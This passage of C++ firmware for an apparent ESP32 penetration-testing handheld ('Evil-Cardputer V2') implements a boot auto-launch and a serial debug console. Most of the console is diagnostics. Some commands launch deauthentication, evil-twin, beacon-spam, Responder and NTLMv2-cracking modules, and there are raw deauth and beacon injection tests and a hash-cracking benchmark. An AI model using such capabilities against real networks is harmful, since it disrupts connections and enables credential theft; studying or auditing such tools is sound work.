                board().id, (unsigned)(ESP.getFreeHeap() / 1024), s_count, sd ? 1 : 0);

  // V1 auto-launch at boot: if startatboot is set, count down (any key cancels)
  // then run casetostartatboot. The index is a menu position, as in V1.
  if (storage().cfgInt("startatboot", 0)) {
    int idx = storage().cfgInt("casetostartatboot", -1);
    int cd  = storage().cfgInt("boot_countdown", 3);
    if (idx >= 0 && idx < s_count) {
      Display& d = *board().display;
      bool cancel = false;
      for (int s = cd; s > 0 && !cancel; --s) {
        char l1[40]; snprintf(l1, sizeof(l1), "in %ds  (any key cancels)", s);
        drawStatus(d, "Auto-launch", l1, s_labels[idx], color::Yellow);
        uint32_t t = millis();
        while (millis() - t < 1000) {
          board().input->update();
          int rq;
          // V1 kpAny(): ANY key cancels, including printable letters (which produce
          // nextChar(), not next()) and serial bytes. (A5)
          if (board().input->next() != Nav::NONE || board().input->nextChar() ||
              pollSerial(rq) != Nav::NONE) { cancel = true; break; }
          delay(10);
        }
      }
      if (!cancel) { runModule(idx); }
      s_menu->draw();
    }
  }
}

// Minimal serial console: lets the menu be driven headlessly for testing
// (ping / sysinfo / up / down / ok / back / run N). Returns a Nav action, and
// sets runReq to a module index for "run N".
static String s_cmd;
static char   s_injKey = 0;   // serial- or web-injected ctx.key (scripted audits / nav-input)
static Nav    s_webNav  = Nav::NONE;        // web-injected Nav (captive portal /nav-input)
void kernelInjectNav(Nav n) { s_webNav = n; }
void kernelInjectKey(char c) { s_injKey = c; }

void kernelRebuildMenu() {
  if (!s_factory || s_count <= 0) return;
  delete s_menu; s_menu = nullptr;
  if (storage().cfgInt("menu_categorized", 1))
    s_menu = new CatMenu(*board().display, s_labels, s_itemcat, s_count);
  else
    s_menu = new Menu(*board().display, "Evil V2", s_labels, s_count);
  if (s_menu) s_menu->draw();
}
static Module* s_activeModule = nullptr;   // the running module, for its onSerial() console
static bool    s_forceHome    = false;     // 'home' serial cmd: force-exit the active module (audit harness)
// Weak default for boards that don't wrap M5Unified (core2/generic). Cardputer overrides it with
// the real M5.getBoard() enum. Strong definition in the linked board file wins over this.
int __attribute__((weak)) boardHwId() { return -1; }
// Weak default for boards without physical stick buttons (cardputer/cyd/generic). The stick
// family's board file provides the strong version that drives the real GPIO-read path.
void __attribute__((weak)) boardStickInject(uint8_t, uint32_t) {}
static Nav pollSerial(int& runReq) {
  runReq = -1;
  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n' || c == '\r') {
      String cmd = s_cmd; s_cmd = ""; cmd.trim();
      if (cmd.length() == 0) continue;
      if (cmd == "ping") Serial.println("[SER] pong");   // V1 ino:3652 byte-exact
      else if (cmd == "frm") { extern void boardFrameStats(bool); boardFrameStats(true); }
      else if (cmd == "boardinfo") {   // DEBUG: raw M5 board enum + facade display geometry
        Serial.printf("boardinfo id=%s hw=%d disp=%dx%d\n",
                      board().id, boardHwId(), (int)board().display->width(), (int)board().display->height());
      }
      else if (cmd.startsWith("btn")) {   // DIAGNOSTIC: inject a synthetic stick button/chord so the
        // no-keyboard nav + glyph-keyboard logic can be driven and screenshotted over serial
        // (no physical press). usage: btn <up|dw|sel|updw|dwsel> [ms]. No-op off a stick.
        String a = cmd.substring(3); a.trim();
        int sp = a.indexOf(' '); String name = sp < 0 ? a : a.substring(0, sp);
        uint32_t ms = sp < 0 ? 0 : (uint32_t)a.substring(sp + 1).toInt();
        uint8_t m = 0;
        if (name == "up") m = 1; else if (name == "dw" || name == "down") m = 2;
        else if (name == "sel" || name == "ok") m = 4;
        else if (name == "updw") m = 3; else if (name == "dwsel") m = 6;
        else if (name == "upsel") m = 5;   // UP+SEL chord = LEFT on 3-button boards (Core Fire / StickC+)
        if (m) { boardStickInject(m, ms); Serial.printf("[BTN] mask=%u ms=%u\n", m, (unsigned)(ms ? ms : 150)); }
        else Serial.println("[BTN] usage: btn <up|dw|sel|updw|upsel|dwsel> [ms]");
      }
      else if (cmd == "gfxbench") { extern void boardGfxBench(); boardGfxBench(); }
      else if (cmd == "heapdbg") {   // largest free block per caps region (diagnose the 32K-canvas fit)
        Serial.printf("[HEAP] 8BIT lblk=%uK free=%uK | DMA lblk=%uK free=%uK | INTERNAL lblk=%uK free=%uK\n",
          (unsigned)(heap_caps_get_largest_free_block(MALLOC_CAP_8BIT)/1024), (unsigned)(heap_caps_get_free_size(MALLOC_CAP_8BIT)/1024),
          (unsigned)(heap_caps_get_largest_free_block(MALLOC_CAP_DMA)/1024),  (unsigned)(heap_caps_get_free_size(MALLOC_CAP_DMA)/1024),
          (unsigned)(heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL)/1024), (unsigned)(heap_caps_get_free_size(MALLOC_CAP_INTERNAL)/1024));
      }
#if defined(BOARD_TAB5)
      else if (cmd == "imu") { extern void boardImuDump(); boardImuDump(); }
      else if (cmd.startsWith("rot ")) {   // rot <0-3>: live rotation test (not persisted)
        boardSetRotation(cmd.substring(4).toInt());
        if (s_menu && s_activeModule == nullptr) s_menu->draw();
      }
      else if (cmd.startsWith("srvtest")) {   // srvtest on|off: start/stop the C6 node GATT server directly
        String a = cmd.substring(7); a.trim();
        static C6BLE::Node s_srv;
        if (a == "off") { s_srv.stop(); Serial.println("[SRVTEST] node stopped"); }
        else { s_srv.begin(); delay(300);
               Serial.printf("[SRVTEST] node SRV_START sent; C6 adv set_fields=%d start=%d (0=OK), conns=%d\n",
                             s_srv.advSetFieldsRc(), s_srv.advStartRc(), s_srv.connCount()); }
      }
#endif
      else if (cmd == "ntlmbench" || cmd.startsWith("ntlmbench ")) {
        // Isolate the NTLMv2 per-word crypto (NT hash + 2x HMAC-MD5), no display, to tell
        // crypto throughput apart from UI/flush overhead. Prints H/s over `iters` words.
        uint32_t iters = (cmd.length() > 9) ? (uint32_t)cmd.substring(10).toInt() : 0;
        if (iters == 0) iters = 40000;
        const char* pw = "Password123"; size_t l = strlen(pw);
        uint8_t nt[16], v2[16], resp[16];
        uint8_t id[64]; int idLen = 0; for (const char* p = "ADMINEVILCORP"; *p; ++p) { id[idLen++] = (uint8_t)*p; id[idLen++] = 0; }
        uint8_t msg[64]; for (int i = 0; i < 64; ++i) msg[i] = (uint8_t)i;
        uint32_t t0 = millis();
        for (uint32_t n = 0; n < iters; ++n) {
          uint8_t u[64]; for (size_t i = 0; i < l; ++i) { u[2 * i] = pw[i]; u[2 * i + 1] = 0; }
          ntlm_detail::MD4_CTX c; ntlm_detail::md4_init(&c); ntlm_detail::md4_update(&c, u, l * 2); ntlm_detail::md4_final(nt, &c);
          ntlm_detail::hmac_md5(nt, 16, id, idLen, v2);
          ntlm_detail::hmac_md5(v2, 16, msg, 64, resp);
        }
        uint32_t dt = millis() - t0;
        uint32_t hps = dt ? (uint32_t)((uint64_t)iters * 1000 / dt) : 0;
        Serial.printf("[NTLMBENCH] %u iters, %u ms, %u H/s (%u.%u kH/s)\n",
                      (unsigned)iters, (unsigned)dt, (unsigned)hps, (unsigned)(hps / 1000), (unsigned)((hps % 1000) / 100));
        (void)resp;
      }
      else if (cmd == "sysinfo") {
        // V1 ino:3739: json off -> V1 text; json on -> V1 keys (+ V2 extras appended,
        // which a V1 parser ignores). stack_free_b = loop-task high-water * 4.
        bool wc = WiFi.status() == WL_CONNECTED;
        unsigned psK = ESP.getPsramSize() / 1024, psFreeK = ESP.getFreePsram() / 1024;
        unsigned heapK = ESP.getFreeHeap() / 1024, minHeapK = ESP.getMinFreeHeap() / 1024;
        unsigned long up = millis() / 1000;
        unsigned stackFreeB = (unsigned)(uxTaskGetStackHighWaterMark(NULL) * 4);
        unsigned maxblkK = ESP.getMaxAllocHeap() / 1024;
        if (s_jsonOut)
          Serial.printf("{\"board\":\"%s\",\"heap_k\":%u,\"min_heap_k\":%u,\"stack_free_b\":%u,\"psram_k\":%u,\"psram_free_k\":%u,\"uptime_s\":%lu,\"wifi\":%s,\"maxblk_k\":%u,\"modules\":%d,\"sd\":%d}\n",
                        board().id, heapK, minHeapK, stackFreeB, psK, psFreeK, up, wc ? "true" : "false",
                        maxblkK, s_count, storage().sdOk() ? 1 : 0);
        else
          Serial.printf("Board: %s\nHeap: %uK free (min %uK)\nStack: %uB free (loop, min)\nPSRAM: %uK (%uK free)\nUptime: %lus\nWiFi: %s\nCPU: %u MHz\n",
                        board().id, heapK, minHeapK, stackFreeB, psK, psFreeK, up, wc ? "connected" : "off",
                        (unsigned)getCpuFrequencyMhz());
      }
      else if (cmd == "up")    { Serial.println(F("[NAV] up"));    return Nav::UP; }    // V1 [NAV] acks (ino:3698)
      else if (cmd == "down")  { Serial.println(F("[NAV] down"));  return Nav::DOWN; }
      else if (cmd == "left")  { Serial.println(F("[NAV] left"));  return Nav::LEFT; }
      else if (cmd == "right") { Serial.println(F("[NAV] right")); return Nav::RIGHT; }
      else if (cmd == "ok" || cmd == "enter") { Serial.println(F("[NAV] enter")); return Nav::SELECT; }
      else if (cmd == "back")  { Serial.println(F("[NAV] back"));  return Nav::BACK; }
      // Audit harness: force-return to the menu from ANY module/sub-state (the kernel loop
      // breaks out regardless of the module's own back logic), so a sweep never stalls on a
      // module that doesn't exit on BACK. No-op (already at menu) when nothing is running.
      else if (cmd == "home") { s_forceHome = true; Serial.println("home"); }
      // Audit harness: where am I + RAM, in one line. atMenu=1 when no module is running.
      else if (cmd == "state") {
        // V1 ino:3755: inMenu/op/cursor/cursor_name. inMenu = no module running;
        // op = a module is running; cursor = menu index; name = that label.
        bool inMenu = (s_activeModule == nullptr);
        int cursor = s_menu ? s_menu->index() : -1;
        const char* cur = (inMenu && cursor >= 0 && cursor < s_count) ? (s_labels[cursor] ? s_labels[cursor] : "") : "";
        if (s_jsonOut)
          Serial.printf("{\"inMenu\":%s,\"op\":%s,\"cursor\":%d,\"cursor_name\":\"%s\",\"module\":\"%s\",\"heap_k\":%u,\"min_heap_k\":%u,\"maxblk_k\":%u}\n",
                        inMenu ? "true" : "false", s_activeModule ? "true" : "false", cursor, cur,
                        s_activeModule ? s_activeModule->name() : "menu",
                        (unsigned)(ESP.getFreeHeap() / 1024), (unsigned)(ESP.getMinFreeHeap() / 1024),
                        (unsigned)(ESP.getMaxAllocHeap() / 1024));
        else
          Serial.printf("inMenu=%d op=%d cursor=%d name=%s\n",
                        inMenu ? 1 : 0, s_activeModule ? 1 : 0, cursor, cur);
      }
      else if (cmd == "reboot") { Serial.println("reboot"); delay(120); ESP.restart(); }
      else if (cmd == "test5g") {   // DEBUG: validate esp_wifi_set_channel on 5GHz (C5 dual-band)
        WiFi.mode(WIFI_STA);
#if defined(EVIL_DUALBAND)
        esp_err_t bm = esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
        Serial.printf("[TEST5G] set_band_mode(AUTO) rc=0x%x\n", (int)bm);
#else
        Serial.println("[TEST5G] EVIL_DUALBAND not defined on this build");
#endif
        const uint8_t chs[] = {6, 36, 44, 100, 112, 149};
        for (unsigned i = 0; i < sizeof(chs); i++) {
          esp_err_t rc = esp_wifi_set_channel(chs[i], WIFI_SECOND_CHAN_NONE);
          uint8_t prim = 0; wifi_second_chan_t sec; esp_wifi_get_channel(&prim, &sec);
          Serial.printf("[TEST5G] set ch=%u rc=0x%x -> actual=%u\n", chs[i], (int)rc, prim);
          delay(60);
        }
      }
      else if (cmd == "splash") { bootSplash(*board().display, storage().sdOk()); Serial.println("splash"); }  // DEBUG: redraw boot splash for screenshot
      else if (cmd == "splash_nosd") { drawSdErrorScreen(*board().display); Serial.println("splash_nosd"); }   // DEBUG: draw the SD-Card-Error screen (no delay, screenshot-able)
      else if (cmd == "splashimg" || cmd.startsWith("splashimg ")) {   // DEBUG: draw ONLY the CONTAIN-scaled startup image (no title overlay), screenshot-able; optional path arg
        String ip = (cmd.length() > 10) ? cmd.substring(10) : storage().cfgStr("startupImage", "/evil/img/startup.jpg");
        ip.trim();
        bool ok = boardBootImage(ip.c_str());
        Serial.printf("splashimg %s -> %s\n", ip.c_str(), ok ? "SHOWN" : "no-file");
      }
      else if (cmd.startsWith("run ")) {   // V1 runByName: numeric index OR exact module name
        String a = cmd.substring(4); a.trim();
        bool numeric = a.length() > 0; for (size_t i = 0; i < a.length(); i++) if (!isdigit((unsigned char)a[i])) { numeric = false; break; }
        if (numeric) runReq = a.toInt();
        else { kernelRequestModule(a.c_str()); Serial.printf("[RUN] %s\n", a.c_str()); }
      }
      // ---- V1 named module-launch serial aliases (ino:3770-3779 runByName). These queue
      // the module via the chain mechanism (honoured at the menu and after a module exits),
      // the V2 equivalent of V1's runByName from the serial console. ----
      else if (cmd == "deauth")      { kernelRequestModule("Deauther");           Serial.println("[RUN] Deauther"); }
      else if (cmd == "beacon_spam") { kernelRequestModule("Beacon Spam");         Serial.println("[RUN] Beacon Spam"); }
      else if (cmd == "handshake")   { kernelRequestModule("Handshake Master");    Serial.println("[RUN] Handshake Master"); }
      else if (cmd == "evil_twin")   { kernelRequestModule("Evil Twin");           Serial.println("[RUN] Evil Twin"); }
      else if (cmd == "responder")   { kernelRequestModule("Responder");           Serial.println("[RUN] Responder"); }
      else if (cmd == "crack_ntlm")  { kernelRequestModule("Crack NTLMv2");        Serial.println("[RUN] Crack NTLMv2"); }
      else if (cmd == "cctv_scan")   { kernelRequestModule("CCTV Toolkit");        Serial.println("[RUN] CCTV Toolkit"); }
      else if (cmd == "scan_hosts")  { kernelRequestModule("Scan Network Hosts");  Serial.println("[RUN] Scan Network Hosts"); }
      else if (cmd == "scan_full")   { kernelRequestModule("Scan Network Full");   Serial.println("[RUN] Scan Network Full"); }
      else if (cmd == "wardrive")    { kernelRequestModule("Wardriving");          Serial.println("[RUN] Wardriving"); }
      // ---- V1 simple serial commands (ino:3671, 3827-3832, 3930) ----
      else if (cmd == "version") {   // V1 ino:3671: json on -> JSON, else text
        if (s_jsonOut) Serial.println(F("{\"fw\":\"V2 (V1-mirror)\",\"year\":2026}"));
        else Serial.println(F("Evil-Cardputer V2 (V1-mirror) 2026"));
      }
      else if (cmd == "wifi_status") {
        // V1 ino:3827: human text by default; JSON only when 'json on' (V2 superset).
        if (s_jsonOut)
          Serial.printf("{\"wifi\":%d,\"ip\":\"%s\",\"rssi\":%d}\n",
                        (int)WiFi.status(), WiFi.localIP().toString().c_str(), (int)WiFi.RSSI());
        else if (WiFi.status() == WL_CONNECTED)
          Serial.printf("Connected '%s' IP:%s RSSI:%d\n", WiFi.SSID().c_str(), WiFi.localIP().toString().c_str(), WiFi.RSSI());
        else Serial.println(F("WiFi not connected"));
      }
      else if (cmd == "wifi_disconnect") { radio().setLinkWanted(false); WiFi.disconnect(); Serial.println(F("[WiFi] Disconnected")); }
      else if (cmd.startsWith("set_ssid ")) {       // V1 cloneSSIDForCaptivePortal -> portal_ssid
        String v = cmd.substring(9); v.trim();
        if (v.length()) { storage().cfgSetStr("portal_ssid", v.c_str()); Serial.printf("SSID set: %s\n", v.c_str()); }
        else Serial.println(F("Usage: set_ssid <name>"));
      }
      else if (cmd.startsWith("set_password ")) {   // V1 captivePortalPassword -> portal_pass
        String v = cmd.substring(13);
        if (v.length() >= 8 || v.length() == 0) { storage().cfgSetStr("portal_pass", v.c_str()); Serial.printf("Password set (%d chars)\n", v.length()); }
        else Serial.println(F("Password >=8 chars or empty"));
      }
      else if (cmd == "shot") boardScreenshotDump();
#if defined(BOARD_TAB5)
      else if (cmd == "sdwtest") {   // SD write/read self-test (diagnose silent module aborts)
        fs::FS& fs = evilFS();
        fs::File f = fs.open("/evil/_sdwtest.txt", FILE_WRITE);
        if (!f) { Serial.println("[SDW] OPEN-FOR-WRITE FAILED (SD read-only or no /evil?)"); }
        else {
          size_t w = f.print("tab5-sd-write-ok-42"); f.close();
          fs::File g = fs.open("/evil/_sdwtest.txt", FILE_READ);
          String back = g ? g.readString() : String("");
          if (g) g.close();
          Serial.printf("[SDW] wrote=%u readback='%s' -> %s\n", (unsigned)w, back.c_str(),
                        back == "tab5-sd-write-ok-42" ? "SD WRITE OK" : "SD WRITE BROKEN");
          fs.remove("/evil/_sdwtest.txt");
        }
        // mimic raw_sniff exactly: storage().open(subdir path, "w", makeParent)
        Serial.printf("[SDW] sdOk=%d\n", storage().sdOk() ? 1 : 0);
        fs::File h = storage().open("/evil/sniffer/_t.pcap", "w", true);
        Serial.printf("[SDW] storage.open('/evil/sniffer/_t.pcap','w',makeParent) -> %s\n", h ? "OK" : "FAILED");
        if (h) { h.print("x"); h.close(); storage().remove("/evil/sniffer/_t.pcap"); }
      }
      else if (cmd.startsWith("c6blescan")) {   // verify custom-C6 BLE scan (evil_ble on the C6)
        s_c6_blecnt = 0; s_c6_blerssi = 0;
        esp_hosted_register_custom_callback(C6_MSG_BLEADV, c6_bleadv_probe, nullptr);
        uint8_t sc[6] = { 1, 1, 160 & 0xff, 160 >> 8, 160 & 0xff, 160 >> 8 };   // active scan
        esp_err_t r = esp_hosted_send_custom_data(C6_MSG_BLESCAN, sc, 6);
        Serial.printf("[C6BLE] scan START r=%d, 5s...\n", r);
        uint32_t t0 = millis(); while (millis() - t0 < 5000) delay(50);
        uint8_t stop[1] = { 0 };
        esp_hosted_send_custom_data(C6_MSG_BLESCAN, stop, 1);
        esp_hosted_register_custom_callback(C6_MSG_BLEADV, nullptr, nullptr);
        Serial.printf("[C6BLE] adv reports=%u last_rssi=%d (>0 => C6 BLE scan WORKS)\n",
                      (unsigned)s_c6_blecnt, s_c6_blerssi);
      }
      else if (cmd.startsWith("c6deauth")) {   // verify custom-C6 STA RAW TX: inject deauth to a dummy BSSID
        int ch = cmd.length() > 9 ? cmd.substring(9).toInt() : 6; if (ch < 1 || ch > 13) ch = 6;
        s_c6_dsent = 0; s_c6_derr = 0; s_c6_dgot = false;
        esp_hosted_register_custom_callback(C6_MSG_RESULT, c6_deauth_res, nullptr);
        uint8_t dc[9] = { (uint8_t)ch, 0x02, 0x11, 0x22, 0x33, 0x44, 0x55, 60, 0 };   // dummy bssid, count=60
        esp_err_t r = esp_hosted_send_custom_data(C6_MSG_DEAUTH, dc, 9);
        Serial.printf("[C6TX] deauth ch=%d dummy-bssid 02:11:22:33:44:55 count=60 r=%d, waiting result...\n", ch, r);
        uint32_t t0 = millis(); while (millis() - t0 < 5000 && !s_c6_dgot) delay(50);
        Serial.printf("[C6TX] C6 deauth result: sent=%u last_err=%d (sent>0 => C6 RAW TX WORKS; sniff ch%d)\n",
                      (unsigned)s_c6_dsent, s_c6_derr, ch);
      }
      else if (cmd.startsWith("c6beacon")) {   // verify custom-C6 RAW TX: beacon a test SSID + report sent count
        String arg = cmd.length() > 9 ? cmd.substring(9) : String(""); arg.trim();
        if (arg == "stop" || !arg.length()) {
          uint8_t stop[2] = { 6, 0 };
          esp_hosted_send_custom_data(C6_MSG_BEACON, stop, 2);
          Serial.println("[C6TX] beacon stopped");
        } else {
          uint8_t ch = 6; String ssid = arg;
          int sp = arg.indexOf(' ');
          if (sp > 0 && arg.substring(0, sp).toInt() > 0) { ch = (uint8_t)arg.substring(0, sp).toInt(); ssid = arg.substring(sp + 1); ssid.trim(); }
          int sl = ssid.length(); if (sl > 32) sl = 32;
          uint8_t pl[2 + 32]; pl[0] = ch; pl[1] = (uint8_t)sl; memcpy(pl + 2, ssid.c_str(), sl);
          s_c6_beacon_sent = 0; s_c6_beacon_run = 0; s_c6_beacon_err = 0;
          esp_hosted_register_custom_callback(C6_MSG_BEACON_RES, c6_beacon_res, nullptr);
          esp_err_t r = esp_hosted_send_custom_data(C6_MSG_BEACON, pl, 2 + sl);
          Serial.printf("[C6TX] beacon START ch=%u ssid='%s' r=%d (scan for it)...\n", ch, ssid.c_str(), r);
          uint32_t t0 = millis();
          while (millis() - t0 < 4000) delay(100);
          Serial.printf("[C6TX] C6 reports: running=%d sent=%u last_err=%d  (sent>0 => C6 RAW TX WORKS)\n",
                        s_c6_beacon_run, (unsigned)s_c6_beacon_sent, s_c6_beacon_err);
          Serial.println("[C6TX] still beaconing - 'c6beacon stop' to end");
        }
      }
      else if (cmd.startsWith("c6test")) {   // verify custom-C6 promiscuous forwarding end-to-end
        int ch = cmd.length() > 7 ? cmd.substring(7).toInt() : 1; if (ch < 1 || ch > 13) ch = 1;
        esp_hosted_register_custom_callback(C6_MSG_RXFRAME, c6_rxframe_probe, nullptr);
        s_c6_rxframes = 0; s_c6_rxbytes = 0;
        uint8_t on[2] = { 1, (uint8_t)ch };
        esp_err_t r = esp_hosted_send_custom_data(C6_MSG_PROMISC, on, 2);
        Serial.printf("[C6TEST] promisc ON ch=%d r=%d, capturing 5s...\n", ch, r);
        uint32_t t0 = millis();
        while (millis() - t0 < 5000) delay(50);
        uint8_t off[2] = { 0, (uint8_t)ch };
        esp_hosted_send_custom_data(C6_MSG_PROMISC, off, 2);
        esp_hosted_register_custom_callback(C6_MSG_RXFRAME, nullptr, nullptr);
        Serial.printf("[C6TEST] frames=%u bytes=%u (>0 => custom C6 promiscuous WORKS)\n",
                      (unsigned)s_c6_rxframes, (unsigned)s_c6_rxbytes);
      }
      else if (cmd.startsWith("c6flashstream")) {   // OTA-flash the C6 slave by streaming the .bin over serial
        // ACK-paced: the host waits for "RDY", then sends one CHUNK and waits for "A <n>" before
        // the next, so the host never outruns the C6 OTA write rate (no RX-buffer overflow).
        const uint32_t CHUNK = 4096;
        uint32_t total = (uint32_t)cmd.substring(13).toInt();
        esp_err_t r = rpc_ota_begin();
        if (r != ESP_OK || total == 0) { Serial.printf("[C6OTA] begin FAILED r=%d total=%u\n", r, (unsigned)total); }
        else {
          static uint8_t buf[CHUNK]; uint32_t got = 0; bool ok = true;
          Serial.printf("[C6OTA] RDY %u\n", (unsigned)total);     // host: start sending CHUNK-sized blocks
          while (got < total) {
            uint32_t want = total - got; if (want > CHUNK) want = CHUNK;
            uint32_t n = 0, t0 = millis();
            while (n < want) {
              if (Serial.available()) { int k = Serial.read(buf + n, want - n); if (k > 0) { n += k; t0 = millis(); } }
              else { if (millis() - t0 > 8000) break; delay(1); }
            }
            if (n < want) { Serial.printf("[C6OTA] TIMEOUT at %u/%u\n", (unsigned)got, (unsigned)total); ok = false; break; }
            r = rpc_ota_write(buf, n);
            if (r != ESP_OK) { Serial.printf("[C6OTA] write FAIL at %u r=%d\n", (unsigned)got, r); ok = false; break; }
            got += n;
            Serial.printf("[C6OTA] A %u\n", (unsigned)got);        // ACK -> host sends next CHUNK
          }
          if (ok && got == total) {
            r = rpc_ota_end(); Serial.printf("[C6OTA] streamed %u bytes, end r=%d\n", (unsigned)got, r);
            if (r == ESP_OK) {
              Serial.println("[C6OTA] activating -> C6 reboots into the new slave (link drops briefly)");
              r = rpc_ota_activate(); Serial.printf("[C6OTA] activate r=%d\n", r);
            }
          }
        }
      }
      else if (cmd.startsWith("c6flash")) {   // OTA-flash the C6 slave from an SD .bin over ESP-Hosted
        String path = cmd.length() > 8 ? cmd.substring(8) : String("/network_adapter.bin");
        path.trim(); if (!path.length()) path = "/network_adapter.bin";
        fs::File f = evilFS().open(path.c_str(), FILE_READ);
        if (!f || f.isDirectory()) { Serial.printf("[C6OTA] cannot open %s\n", path.c_str()); if (f) f.close(); }
        else {
          size_t total = f.size();
          Serial.printf("[C6OTA] C6 slave flash from %s (%u bytes). begin...\n", path.c_str(), (unsigned)total);
          esp_err_t r = rpc_ota_begin();
          if (r != ESP_OK) { Serial.printf("[C6OTA] begin FAILED r=%d (C6 OTA unsupported?)\n", r); f.close(); }
          else {
            static uint8_t buf[2048]; size_t sent = 0; bool ok = true;
            while (f.available()) {
              int n = f.read(buf, sizeof(buf));
              if (n <= 0) break;
              r = rpc_ota_write(buf, (uint32_t)n);
              if (r != ESP_OK) { Serial.printf("[C6OTA] write FAILED at %u r=%d\n", (unsigned)sent, r); ok = false; break; }
              sent += n;
              if ((sent & 0xFFFF) < 2048) Serial.printf("[C6OTA] %u/%u\n", (unsigned)sent, (unsigned)total);
            }
            f.close();
            if (ok) {
              r = rpc_ota_end(); Serial.printf("[C6OTA] wrote %u bytes, end r=%d\n", (unsigned)sent, r);
              if (r == ESP_OK) {
                Serial.println("[C6OTA] activating -> C6 reboots into the new slave (WiFi/BLE link drops briefly)");
                r = rpc_ota_activate(); Serial.printf("[C6OTA] activate r=%d\n", r);
              }
            }
          }
        }
      }
#endif
      else if (cmd == "clr") Serial.printf("CLR %u\n", (unsigned)boardDirectClearCount(true));
      else if (cmd.startsWith("key ")) {   // V1 ino:3706: integer ASCII/key code 1-255 -> inject + [NAV] ack
        int code = cmd.substring(4).toInt();
        s_injKey = (code > 0 && code < 256) ? (char)code : (cmd.length() > 4 ? cmd.charAt(4) : ' ');
        if (code > 0 && code < 256) Serial.printf("[NAV] key %d\n", code);
      }
      else if (cmd.startsWith("cfg ")) {          // cfg <key> <value>  (scriptable config/NVS)
        String rest = cmd.substring(4); rest.trim();
        int sp = rest.indexOf(' ');
        if (sp > 0) { String k = rest.substring(0, sp); String v = rest.substring(sp + 1);
          storage().cfgSetStr(k.c_str(), v.c_str()); Serial.printf("cfg %s set\n", k.c_str()); }
        else Serial.println("cfg usage: cfg <key> <value>");
      }
      else if (cmd.startsWith("cfgget ")) {      // read back a config value (audit)
        String k = cmd.substring(7); k.trim();
        Serial.printf("cfg %s=%s\n", k.c_str(), storage().cfgStr(k.c_str(), "").c_str());
      }
      else if (cmd == "menudump") {        // print the live menu labels in order (audit, V2-only)
        for (int i = 0; i < s_count; ++i) Serial.printf("MD %d\t%s\n", i, s_labels[i] ? s_labels[i] : "");
        Serial.println("MD_END");
      }
      else if (cmd == "menu") {            // V1 ino:3710 byte-faithful (json on -> JSON, else text)
        int cursor = s_menu ? s_menu->index() : 0;
        if (s_jsonOut) {
          Serial.printf("{\"cursor\":%d,\"count\":%d,\"items\":[", cursor, s_count);
          for (int i = 0; i < s_count; i++) Serial.printf("%s{\"i\":%d,\"n\":\"%s\"}", i ? "," : "", i, s_labels[i] ? s_labels[i] : "");
          Serial.println("]}");
        } else {
          Serial.printf("=== Menu (cursor=%d/%d) ===\n", cursor, s_count);
          for (int i = 0; i < s_count; i++) Serial.printf("%2d %s %s\n", i, i == cursor ? ">" : " ", s_labels[i] ? s_labels[i] : "");
        }
      }
      else if (cmd.startsWith("search ")) {   // V1: filter the menu, then up/down/run
        String q = cmd.substring(7); q.trim();
        if (s_menu) s_menu->setSearch(q.c_str());
        Serial.printf("search: '%s'\n", q.c_str());
      }
      else if (cmd == "search_clear") { if (s_menu) s_menu->clearSearch(); Serial.println(F("search cleared")); }
      else if (cmd.startsWith("config_set ")) {   // V1 ino:3863 alias (writes config.txt + [CFG] ack)
        String rest = cmd.substring(11); rest.trim();
        int sp = rest.indexOf(' ');
        if (sp < 0) { Serial.println(F("Usage: config_set <key> <value>")); }
        else { String k = rest.substring(0, sp); k.trim(); String v = rest.substring(sp + 1);
          if (k.length() == 0) Serial.println(F("Usage: config_set <key> <value>"));
          else { storage().cfgSetStr(k.c_str(), v.c_str()); Serial.printf("[CFG] %s = %s\n", k.c_str(), v.c_str()); } }
      }
      else if (cmd == "config_get" || cmd.startsWith("config_get ")) {   // V1 ino:3886: dump config.txt (all or one key)
        String k = cmd.length() > 10 ? cmd.substring(10) : String(""); k.trim();
        if (k.length()) Serial.printf("[CFG] %s = %s\n", k.c_str(), storage().cfgStr(k.c_str(), "").c_str());
        else { String all; if (storage().readText("/evil/config/config.txt", all)) Serial.print(all);
               else Serial.println(F("[CFG] config.txt not found")); }
      }
      else if (cmd == "wifistat") {
        Serial.printf("{\"wifi\":%d,\"ip\":\"%s\",\"rssi\":%d}\n",
                      (int)WiFi.status(), WiFi.localIP().toString().c_str(), (int)WiFi.RSSI());
      }
      else if (cmd == "gps" || cmd == "gps_status" || cmd.startsWith("gps ")) {   // HAT GNSS UART probe (auto-detect baud); gps_status = V1 fix check
        // 'gps <pin>' still forces an explicit RX. With no arg, resolve the RX the SAME way GpsCore
        // does (PINGEQUA: gps_status probed hat_a/1 while the GPS modules used pins.gps_rx=G15, so it
        // read 0 bytes on ADV). Additive: the hat_a/1 fallback is unchanged when nothing is configured.
        int rx;
        if (cmd.length() > 4) rx = cmd.substring(4).toInt();
        else {
          int rc = storage().cfgInt("gps_rx", -1);
          if      (rc >= 0)                      rx = rc;                   // saved GPS Diagnostics RX
          else if (board().pins.gps_rx >= 0)     rx = board().pins.gps_rx; // board-declared GNSS UART (ADV: 15)
          else                                   rx = (board().pins.hat_a >= 0 ? board().pins.hat_a : 1);  // legacy default
        }
        const uint32_t bauds[] = {115200, 9600, 38400};   // V1 baudrate_gps=115200 first
        HardwareSerial gs(1);
        for (uint32_t b : bauds) {
          gs.begin(b, SERIAL_8N1, rx, -1);
          uint32_t t = millis(); int bytes = 0; String line, first, sample;
          while (millis() - t < 1800) {
            while (gs.available()) { char c = (char)gs.read(); bytes++;
              if (sample.length() < 48) sample += (c >= 32 && c < 127) ? c : '.';
              if (c == '\n') { if (first.isEmpty() && line.startsWith("$")) first = line; line = ""; }
              else if (c != '\r' && line.length() < 120) line += c; }
          }
          gs.end();
          Serial.printf("[GPS] rx=%d baud=%lu bytes=%d nmea=%s raw=\"%s\"\n",
                        rx, (unsigned long)b, bytes, first.length() ? first.c_str() : "-", sample.c_str());
          if (bytes > 20) break;
        }
      }
      else if (cmd == "ir ls") {                 // V1 ir console: list /evil/ir/*.ir
        File dir = SD.open("/evil/ir"); int n = 0;
        if (dir) { for (File e = dir.openNextFile(); e; e = dir.openNextFile()) {
          String nm = e.name(); if (nm.endsWith(".ir")) { Serial.printf("ir  %s\n", nm.c_str()); n++; } e.close(); }
          dir.close(); }
        Serial.printf("ir ls: %d file(s)\n", n);
      }
      else if (cmd.startsWith("ir add ")) {      // V1 'ir add <name>': receive a .ir over serial
        String name = cmd.substring(7); name.trim();
        int sl = name.lastIndexOf('/'); if (sl >= 0) name = name.substring(sl + 1);   // basename
